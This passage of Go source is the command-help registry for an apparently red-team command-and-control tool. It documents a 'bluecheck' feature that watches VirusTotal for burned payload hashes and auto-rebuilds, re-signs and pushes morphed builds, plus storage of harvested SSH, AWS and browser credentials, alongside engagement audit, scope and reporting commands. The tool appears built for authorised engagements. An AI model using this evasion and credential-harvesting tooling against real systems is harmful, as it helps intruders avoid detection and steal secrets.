			{"morph <sha256>", "rebuild+sign+morph-push to peers running that (burned) hash"},
			{"history", "recent burns + auto-repair audit events"},
		},
		examples: []string{
			"bluecheck watch ~/rascal-out",
			"bluecheck add 44d88612fea8a8f36de82e1278abb02f eicar-test",
			"bluecheck webhook add slack https://hooks.slack.com/services/T/B/xxxx",
			"bluecheck on-burn morph",
			"bluecheck rebuild-config ~/.raccoons/rebuild-linux-amd64.json",
			"bluecheck inventory",
		},
		note: "Controller-side; no peer selection needed. Lookup-only — BlueCheck NEVER uploads " +
			"samples. A hash present in VirusTotal means it reached AV vendors (BURNED); a 404 " +
			"means only \"not in VT\", never \"undetected in the wild\". VT lookups require the " +
			"VT_API_KEY env var (a lookup is itself a minor signal). Also on the web console header (🛡 BlueCheck). " +
			"On-burn auto-repair is OPT-IN and FAIL-CLOSED: the default action is notify; rebuild/morph fire only " +
			"when a valid rebuild spec, the kitgen binary, and (for morph) MORPH_SIGN_KEY (env only) + a matched " +
			"peer are all present — otherwise they degrade to notify with a logged reason.",
	},
	"audit": {
		tagline: "Search the active engagement's encrypted audit table",
		synopsis: []string{
			"audit [free-text]",
			"audit --peer <id> --event <type> --actor <handle> --ttp <Txxxx> --since <ts> --limit <n>",
		},
		optional: []helpArg{
			{"[free-text]", "substring match over cmd + detail"},
			{"--peer <id>", "filter by peer id"},
			{"--event <type>", "filter by event type (e.g. cmd_sent, sign_in)"},
			{"--actor <handle>", "filter by operator handle"},
			{"--ttp <Txxxx>", "filter by MITRE ATT&CK technique id"},
			{"--since <ts>", "only entries at/after this timestamp"},
			{"--until <ts>", "only entries at/before this timestamp"},
			{"--limit <n>", "cap rows (default 50)"},
		},
		examples: []string{
			"audit whoami",
			"audit --actor red-lead --ttp T1003 --limit 20",
		},
		note: "Reads the per-engagement encrypted store (store.db). Requires an active engagement " +
			"and $MESH_PSK; on a nosqlite build or without a PSK the store is closed and this warns. " +
			"The audit JSONL file remains the durable record; the store mirrors it for fast queries.",
	},
	"finding": {
		tagline: "Harvested credential findings + scanner import (encrypted store)",
		synopsis: []string{
			"finding [list] [--collector <c>] [--peer <id>] [--type <t>] [--show-value]",
			"finding config [--full on|off]",
			"finding import <scan-file> [--format nmap|nessus|nuclei|burp]",
		},
		optional: []helpArg{
			{"--collector <c>", "filter by collector (ssh, aws, browser, …)"},
			{"--peer <id>", "filter by originating peer"},
			{"--type <t>", "filter by finding type"},
			{"--show-value", "reveal stored cleartext material (only if persist-full was on)"},
			{"config --full on|off", "gate persisting cleartext credential material into the DB"},
			{"import <file>", "parse a scanner export into report findings"},
			{"--format", "force the import parser (else auto-detected)"},
		},
		examples: []string{
			"finding list --collector ssh",
			"finding config --full on",
			"finding import ./scan.nessus",
		},
		note: "Findings are REDACTED BY DEFAULT: only a masked preview is stored. Cleartext lands in the " +
			"DB solely after `finding config --full on`, and even then only inside the adiantum-encrypted " +
			"store on the operator host — never in the audit log. Scanner imports create draft report-findings.",
	},
	"plan": {
		tagline: "Engagement plan: client, scope, phase timeline (encrypted store)",
		synopsis: []string{
			"plan",
			"plan set <key> <value...>",
		},
		optional: []helpArg{
			{"set <key> <value>", "set a plan field (client_id, charge_code, type, focus, targets, exclusions, phase, start_/end_<phase>, outbrief)"},
		},
		examples: []string{
			"plan",
			"plan set phase testing",
			"plan set targets 10.0.0.0/24",
		},
		note: "Stored in the per-engagement encrypted DB. Requires an active engagement + $MESH_PSK.",
	},
	"client": {
		tagline: "Client organisation + points of contact (encrypted store)",
		synopsis: []string{
			"client [list]",
			"client add <id> <company...>",
			"client contact <client-id> <contact-id> <name...>",
			"client rm <id>",
		},
		optional: []helpArg{
			{"add <id> <company>", "create/update a client organisation"},
			{"contact <cid> <id> <name>", "attach a point of contact to a client"},
			{"rm <id>", "delete a client (contacts cascade)"},
		},
		examples: []string{
			"client add acme Acme Corp",
			"client contact acme jo Jo Bloggs",
		},
		note: "Feeds the engagement report header. Stored in the per-engagement encrypted DB.",
	},
	"report-finding": {
		tagline: "Structured report writeups that feed the report generator",
		synopsis: []string{
			"report-finding [list]",
			"report-finding add <critical|high|medium|low|info> <title...>",
			"report-finding rm <id>",
		},
		optional: []helpArg{
			{"add <sev> <title>", "create a draft finding (edit full fields in the web UI)"},
			{"rm <id>", "delete a finding by id"},
		},
		examples: []string{
			"report-finding add high SMB signing not required",
			"rf list",
		},
		note: "Alias: `rf`. Findings sort by severity then order. Scanner imports (`finding import`) also " +
			"populate this list as drafts. Stored in the per-engagement encrypted DB.",
	},
	"migrate": {
		tagline: "Import legacy JSON/JSONL artifacts into the encrypted store",
		synopsis: []string{
			"migrate [--force]",
		},
		optional: []helpArg{
			{"--force", "re-run even if already migrated (audit rows will duplicate)"},
		},
		examples: []string{"migrate"},
		note: "Runs automatically once on first store open per engagement; this is the manual trigger. " +
			"Imports audit/audit.jsonl, notes/notebook.jsonl and bluecheck.json.",
	},
}

// hasHelpFlag reports whether args request usage (-h / --help).
func hasHelpFlag(args []string) bool {
	for _, a := range args {
		if a == "-h" || a == "--help" {
			return true
		}
	}
	return false
}

// printCommandHelp renders CLI help for cmd. It returns false when cmd has no
// documented entry, so the caller can leave the command to its normal handling
// (critical: never swallow `-h` meant for a remote passthrough command).
func printCommandHelp(cmd string) bool {
	e, ok := cmdHelpRegistry[cmd]
	if !ok {
		return false
	}

	fmt.Printf("\n  %s%s%s  %s\n", tui.Bold+tui.BrightWhite, cmd, tui.Reset, tui.Desc(e.tagline))

	fmt.Printf("\n  %sUsage:%s\n", tui.Yellow, tui.Reset)
	for _, s := range e.synopsis {
		fmt.Printf("    %s\n", s)
	}

	if len(e.required) > 0 {
		fmt.Printf("\n  %sRequired:%s\n", tui.BrightGreen, tui.Reset)
		printArgs(e.required, tui.BrightGreen)
	}
	if len(e.optional) > 0 {
		fmt.Printf("\n  %sOptional:%s\n", tui.Cyan, tui.Reset)
		printArgs(e.optional, tui.Cyan)
	}

	if len(e.examples) > 0 {
		fmt.Printf("\n  %sExamples:%s\n", tui.Yellow, tui.Reset)
		for _, ex := range e.examples {
			fmt.Printf("    %s%s%s\n", tui.Gray, ex, tui.Reset)
		}
	}

	if e.note != "" {
		fmt.Printf("\n  %sNote:%s %s\n", tui.Yellow, tui.Reset, wrapIndent(e.note, "        ", 88))
	}

	fmt.Printf("\n  %slegend:%s %s<required>%s  %s[optional]%s\n\n",
		tui.Gray, tui.Reset, tui.BrightGreen, tui.Reset, tui.Cyan, tui.Reset)
	return true
}

// printArgs prints an aligned name/description column for a parameter group.
// Widths are measured in runes, not bytes, so names containing multibyte
// characters (e.g. the … ellipsis) still line up.
func printArgs(args []helpArg, nameColor string) {
	width := 0
	for _, a := range args {
		if n := utf8.RuneCountInString(a.name); n > width {
			width = n
		}
	}
	for _, a := range args {
		pad := strings.Repeat(" ", width-utf8.RuneCountInString(a.name))
		fmt.Printf("    %s%s%s%s  %s\n", nameColor, a.name, tui.Reset, pad, tui.Desc(a.desc))
	}
}

// wrapIndent soft-wraps s at width columns, indenting continuation lines.
func wrapIndent(s, indent string, width int) string {
	words := strings.Fields(s)
	if len(words) == 0 {
		return s
	}
	var b strings.Builder
	lineLen := 0
	for i, w := range words {
		if i > 0 && lineLen+1+len(w) > width {
			b.WriteString("\n")
			b.WriteString(indent)
			lineLen = 0
		} else if i > 0 {
			b.WriteString(" ")
			lineLen++
		}
		b.WriteString(w)
		lineLen += len(w)
	}
	return b.String()
}
